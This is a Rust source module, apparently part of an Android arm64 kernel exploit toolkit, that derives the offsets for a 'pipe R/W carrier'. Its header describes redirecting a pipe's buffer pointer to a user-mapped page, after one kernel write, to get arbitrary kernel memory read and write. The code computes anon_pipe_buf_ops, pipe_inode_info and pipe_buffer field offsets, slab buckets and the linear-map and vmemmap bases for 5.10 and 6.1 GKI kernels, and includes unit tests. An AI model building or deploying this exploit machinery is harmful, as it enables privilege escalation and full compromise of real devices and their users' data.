//! Pipe R/W carrier facts (docs/analysis/pipe-rw-carrier-plan.md).
//!
//! The state both survivors share: one 8-byte kernel write points our own
//! pipe's `pipe_inode_info->bufs` at a user-mapped marker page; from then on
//! `read()`/`write()` on the pipe's fds address arbitrary kernel memory via a
//! crafted `pipe_buffer` armed with `anon_pipe_buf_ops`. Everything here is
//! image-derived; a missing fact withholds the whole block (fail closed) and
//! the stage keeps the legacy miscdevice carrier.

use std::collections::{BTreeMap, BTreeSet};

use crate::btf::Btf;
use crate::kallsyms;

/// Image facts for the node-free pipe R/W carrier.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PipeFacts {
    /// Image offset of `anon_pipe_buf_ops` from `_text`.
    pub anon_pipe_buf_ops: u64,
    /// `sizeof(struct pipe_inode_info)` and its kmalloc bucket.
    pub info_size: u32,
    pub info_alloc: u32,
    /// `struct pipe_inode_info` field offsets.
    pub bufs: u32,
    pub head: u32,
    pub tail: u32,
    /// `sizeof(struct pipe_buffer)` and the default ring allocation
    /// (`PIPE_DEF_BUFFERS == 16` buffers).
    pub buffer_size: u32,
    pub ring_bytes: u32,
    /// `struct pipe_buffer` field offsets.
    pub buffer_page: u32,
    pub buffer_offset: u32,
    pub buffer_len: u32,
    pub buffer_ops: u32,
    pub buffer_flags: u32,
    pub buffer_private: u32,
    /// `sizeof(struct page)`.
    pub struct_page_size: u32,
    /// arm64 linear-map base (`PAGE_OFFSET`) and `VMEMMAP_START`.
    pub page_offset_base: u64,
    pub vmemmap_start: u64,
    /// `btf` or `5.10-template`.
    pub layout_source: &'static str,
}

/// Standard arm64 SLUB kmalloc buckets (power-of-two plus the 96/192
/// intermediates). Returns the smallest bucket that holds `size`.
pub fn kmalloc_bucket(size: u32) -> Option<u32> {
    const BUCKETS: &[u32] = &[
        8, 16, 32, 64, 96, 128, 192, 256, 512, 1024, 2048, 4096, 8192,
    ];
    BUCKETS.iter().copied().find(|bucket| *bucket >= size)
}

/// arm64 5.10 kmalloc buckets: `ARCH_DMA_MINALIGN` is 128 there, so
/// `KMALLOC_MIN_SIZE` is 128 and the 96/192 intermediate caches do not
/// exist (a 176-byte `pipe_inode_info` lands in kmalloc-256).
pub fn kmalloc_bucket_5_10(size: u32) -> Option<u32> {
    const BUCKETS: &[u32] = &[128, 256, 512, 1024, 2048, 4096, 8192];
    BUCKETS.iter().copied().find(|bucket| *bucket >= size)
}

/// The image's real `VMEMMAP_START`: arm64 5.10 subtracts `SZ_2M` from the
/// formula (`-VMEMMAP_SIZE - SZ_2M`); 6.1+ uses the formula directly.
pub fn vmemmap_start_for(
    release: Option<&str>,
    va_bits: u32,
    struct_page_size: u32,
) -> Option<u64> {
    let (_, start) = va_layout(va_bits, struct_page_size)?;
    if release.is_some_and(crate::family::is_5_10) {
        /* 5.10 arm64: VMEMMAP_SIZE = (_PAGE_END(VA_BITS_MIN) - PAGE_OFFSET)
         * >> VMEMMAP_SHIFT = (1 << (va_bits - 1)) >> shift, and
         * VMEMMAP_START = -VMEMMAP_SIZE - SZ_2M (0xfffffffeffe00000 for
         * 39-bit VA / 64-byte struct page). 6.1+ drops the SZ_2M gap and
         * starts at -VMEMMAP_SIZE (0xfffffffe00000000 there). */
        let shift = 12u32.checked_sub(struct_page_size.trailing_zeros())?;
        let size = 1u64 << (va_bits as usize - shift as usize - 1);
        return Some(0u64.wrapping_sub(size).wrapping_sub(0x20_0000));
    }
    Some(start)
}

/// arm64 `PAGE_OFFSET` / `VMEMMAP_START` for the image's VA bits and
/// `sizeof(struct page)`. Rejects layouts where the arithmetic is not the
/// documented 39/48-bit shape.
pub fn va_layout(va_bits: u32, struct_page_size: u32) -> Option<(u64, u64)> {
    if !matches!(va_bits, 39 | 48) {
        return None;
    }
    let struct_page_shift = struct_page_size.trailing_zeros();
    if struct_page_size == 0 || (1u32 << struct_page_shift) != struct_page_size {
        return None;
    }
    /* VMEMMAP_SHIFT = PAGE_SHIFT - STRUCT_PAGE_MAX_SHIFT (12 - 6 on 4 KiB). */
    let vmemmap_shift = 12u32.checked_sub(struct_page_shift)?;
    let page_offset_base = 0u64.wrapping_sub(1u64 << va_bits);
    let vmemmap_start = 0u64.wrapping_sub(1u64 << (va_bits - vmemmap_shift));
    Some((page_offset_base, vmemmap_start))
}

fn field(btf: &Btf, struct_name: &str, name: &str) -> Option<u32> {
    btf.field(struct_name, name)
}

/// The measured 5.10 GKI layout (no BTF): `struct mutex` is 0x30 with the
/// 16-byte `ANDROID_OEM_DATA_ARRAY`, each `wait_queue_head_t` is 0x18, the
/// 5.10 `pipe_inode_info` has no `poll_usage`, and `WATCH_QUEUE` is off.
const PIPE_5_10: (
    u32, // info_size
    u32, // bufs
    u32, // head
    u32, // tail
) = (0xb0, 0xa0, 0x60, 0x64);

/// Derive the pipe facts. `kernel_config` is the image's embedded IKCONFIG
/// (the template's config premises and VA bits). Returns `None` (fail closed)
/// when any fact is absent or the template's premises do not hold.
pub fn derive(
    base: u64,
    symbols: &BTreeMap<String, BTreeSet<u64>>,
    btf: Option<&Btf>,
    kernel_config: Option<&crate::ikconfig::KernelConfig>,
    release: Option<&str>,
) -> Option<PipeFacts> {
    let anon_pipe_buf_ops = kallsyms::unique_with_lto_clones(symbols, "anon_pipe_buf_ops")
        .ok()?
        .checked_sub(base)?
        .into();
    let (info_size, bufs, head, tail, buffer_size, buffer_page, buffer_offset,
         buffer_len, buffer_ops, buffer_flags, buffer_private,
         struct_page_size, layout_source) = match btf {
        Some(btf) => (
            btf.size("pipe_inode_info")?,
            field(btf, "pipe_inode_info", "bufs")?,
            field(btf, "pipe_inode_info", "head")?,
            field(btf, "pipe_inode_info", "tail")?,
            btf.size("pipe_buffer")?,
            field(btf, "pipe_buffer", "page")?,
            field(btf, "pipe_buffer", "offset")?,
            field(btf, "pipe_buffer", "len")?,
            field(btf, "pipe_buffer", "ops")?,
            field(btf, "pipe_buffer", "flags")?,
            field(btf, "pipe_buffer", "private")?,
            btf.size("page")?,
            "btf",
        ),
        None => {
            if !release.is_some_and(crate::family::is_5_10) {
                return None;
            }
            let config = kernel_config?;
            /* The template's struct-mutex and pipe-shape premises. */
            for key in [
                "CONFIG_DEBUG_LOCK_ALLOC",
                "CONFIG_DEBUG_MUTEXES",
                "CONFIG_DEBUG_SPINLOCK",
                "CONFIG_LOCKDEP",
                "CONFIG_WATCH_QUEUE",
            ] {
                if config.value(key) == "y" {
                    return None;
                }
            }
            for key in [
                "CONFIG_MUTEX_SPIN_ON_OWNER",
                "CONFIG_ANDROID_VENDOR_OEM_DATA",
                "CONFIG_ARM64_4K_PAGES",
            ] {
                if config.value(key) != "y" {
                    return None;
                }
            }
            if config.value("CONFIG_ARM64_VA_BITS") != "39" {
                return None;
            }
            let (info_size, bufs, head, tail) = PIPE_5_10;
            (
                info_size, bufs, head, tail, 0x28, 0, 8, 12, 16, 24, 32, 64,
                "5.10-template",
            )
        }
    };
    if buffer_size == 0 {
        return None;
    }
    let info_alloc = if release.is_some_and(crate::family::is_5_10) {
        kmalloc_bucket_5_10(info_size)?
    } else {
        kmalloc_bucket(info_size)?
    };
    let ring_bytes = buffer_size.checked_mul(16)?;
    let va_bits = kernel_config
        .map(|config| config.value("CONFIG_ARM64_VA_BITS"))
        .and_then(|value| value.parse::<u32>().ok())
        .unwrap_or(39);
    let (page_offset_base, _) = va_layout(va_bits, struct_page_size)?;
    let vmemmap_start =
        vmemmap_start_for(release, va_bits, struct_page_size)?;
    Some(PipeFacts {
        anon_pipe_buf_ops,
        info_size,
        info_alloc,
        bufs,
        head,
        tail,
        buffer_size,
        ring_bytes,
        buffer_page,
        buffer_offset,
        buffer_len,
        buffer_ops,
        buffer_flags,
        buffer_private,
        struct_page_size,
        page_offset_base,
        vmemmap_start,
        layout_source,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn kmalloc_buckets_match_the_slub_sizes() {
        assert_eq!(kmalloc_bucket(176), Some(192));
        assert_eq!(kmalloc_bucket_5_10(176), Some(256));
        assert_eq!(kmalloc_bucket_5_10(640), Some(1024));
        assert_eq!(kmalloc_bucket_5_10(128), Some(128));
        assert_eq!(kmalloc_bucket(184), Some(192));
        assert_eq!(kmalloc_bucket(40), Some(64));
        assert_eq!(kmalloc_bucket(9), Some(16));
        assert_eq!(kmalloc_bucket(8193), None);
    }

    #[test]
    fn va_layout_is_the_arm64_39_and_48_bit_shape() {
        assert_eq!(
            va_layout(39, 64),
            Some((0xffffff8000000000, 0xfffffffe00000000))
        );
        assert_eq!(
            va_layout(48, 64),
            Some((0xffff000000000000, 0xfffffc0000000000))
        );
        assert_eq!(va_layout(52, 64), None);
        assert_eq!(va_layout(39, 63), None);
    }

    #[test]
    fn vmemmap_start_is_the_5_10_shape_with_the_2m_gap() {
        let rel = Some("5.10.236-android12-9-00003-gfb24cf99ad97-ab14313284");
        let rel61 = Some("6.1.138-android14-11-g44bda9e8f6e9-ab13792638");
        assert_eq!(vmemmap_start_for(rel, 39, 64), Some(0xfffffffeffe00000));
        assert_eq!(vmemmap_start_for(rel61, 39, 64), Some(0xfffffffe00000000));
    }
}
